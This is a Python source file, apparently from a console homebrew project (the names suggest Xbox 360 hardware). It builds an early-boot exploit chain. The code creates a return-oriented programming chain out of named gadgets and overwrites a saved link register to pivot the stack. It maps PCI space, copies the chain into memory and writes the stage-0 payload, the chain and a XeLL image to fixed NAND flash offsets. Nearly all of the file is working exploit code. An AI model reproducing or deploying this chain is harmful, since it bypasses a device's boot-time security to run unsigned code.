"""Early-boot SMC/SFCX DMA exploit chain and fixed-layout flash payload."""

import struct

from gadgets import *
import iptv
import nand

SMC_STACK_PAGE_VA = 0x3A074000
SMC_STACK_SAVED_LR_OFF = 0x08
SMC_STACK_STAGE_OFF = 0x10
SFCX_PAGE_SIZE = 0x200
SMC_STAGE0_FLASH = 0xF80000
SMC_CHAIN_FLASH = 0xF90000
SMC_XELL_FLASH = 0xFA0000

# The ROP chain lives below the active Phase1 stack page.  Leave space below
# its records for kernel callees' frames, so they cannot overwrite the data
# segment which precedes that scratch space.
SMC_CHAIN_BASE = 0x3A06D000
SMC_CHAIN_SCRATCH_SIZE = 0x2000
SMC_CHAIN_LANDING_SIZE = 0x18


def chain_start_offset():
    data_bytes, _ = iptv.build_data_segment(0, with_game_region=True)
    return len(data_bytes) + SMC_CHAIN_SCRATCH_SIZE + SMC_CHAIN_LANDING_SIZE


SMC_CHAIN_START_OFF = chain_start_offset()
SMC_CHAIN_START = SMC_CHAIN_BASE + SMC_CHAIN_START_OFF


def build_chain():
    data, rop = iptv.build_data_and_chain(
        SMC_CHAIN_BASE,
        xell_flash=SMC_XELL_FLASH,
    )
    # pivot_r31 enters with r1 = SMC_CHAIN_START and restores r30/r31/LR
    # from this landing record.  LR starts the chain at rest31.
    landing = struct.pack(">QQII", 0, 0, GADGETS["rest31"], 0)
    chain = data + b"\x00" * SMC_CHAIN_SCRATCH_SIZE + landing + rop
    if chain[SMC_CHAIN_START_OFF - 8 : SMC_CHAIN_START_OFF - 4] != struct.pack(
        ">I", GADGETS["rest31"]
    ):
        raise RuntimeError(f"chain pivot pair is not at {SMC_CHAIN_START_OFF - 8:#x}")
    if SMC_CHAIN_BASE + len(chain) > SMC_STACK_PAGE_VA:
        raise RuntimeError("SMC chain would overwrite the live stage-0 stack page")
    return chain


def build_stage0(chain_length):
    if chain_length > 0x10000:
        raise RuntimeError("SMC chain does not fit in one PCI mapping window")
    b = iptv.Builder()
    # The RTC reply overwrites 0x50..0x5f in the initial frame.  Start with
    # rest29: its r29/r30 fields may be clobbered harmlessly, while r31 and
    # saved LR survive.  It advances r1 by 0x70, moving call_stack_rest28's
    # arguments past the reply before calling MmMapPCISpace.  Its rest28 tail
    # then supplies memcpy's arguments and enters load_r11.
    g_rest29(b, 0, 0, 0, GADGETS["call_stack_rest28"])
    g_call_stack_rest28(
        b,
        iptv.FLASH_CPU_BASE + SMC_CHAIN_FLASH,
        FUNCS["MmMapPCISpace"],
        iptv.MM_PCI_SPACE_MAPPING_BASE,
        chain_length,
        SMC_CHAIN_BASE,
        GADGETS["load_r11"],
    )
    b.fill(0x50)
    b.add(FUNCS["memcpy"], 0, GADGETS["cf_preload_r5_r4_r3_exit_r11"], 0)
    # After memcpy, pivot_r31 sets r1 from r31 without the MSR setup required
    # by the older pivot gadget.  It consumes SMC_CHAIN_START's landing record.
    g_rest29(b, 0, 0, SMC_CHAIN_START - 0x70, GADGETS["pivot_r31"])
    return b.to_bytes()


def build_stack_payload(chain_length):
    stage = build_stage0(chain_length)
    payload = bytearray(SFCX_PAGE_SIZE)
    # HalSendSMCMessage's epilogue restores LR from offset 0x08.  Entering
    # rest29 skips the RTC reply's clobbered words before the first call.
    payload[SMC_STACK_SAVED_LR_OFF : SMC_STACK_SAVED_LR_OFF + 4] = struct.pack(
        ">I", GADGETS["rest29"]
    )
    end = SMC_STACK_STAGE_OFF + len(stage)
    if end > len(payload):
        raise RuntimeError("SMC stack stage does not fit in one SFCX page")
    payload[SMC_STACK_STAGE_OFF:end] = stage
    return bytes(payload)


def build_flash_payloads(xell):
    """Return fixed (flash offset, data) payloads; only stage 0 is DMA'd."""
    if len(xell) > 0x40000:
        raise RuntimeError("xell image exceeds the allocated xell page")
    chain = build_chain()
    return (
        (SMC_STAGE0_FLASH, build_stack_payload(len(chain))),
        (SMC_CHAIN_FLASH, chain),
        (SMC_XELL_FLASH, xell),
    )


def patch_flash(flash, xell):
    """Write stage 0, the chain and XELL at their fixed raw NAND offsets."""
    return nand.patch_pages(flash, build_flash_payloads(xell))
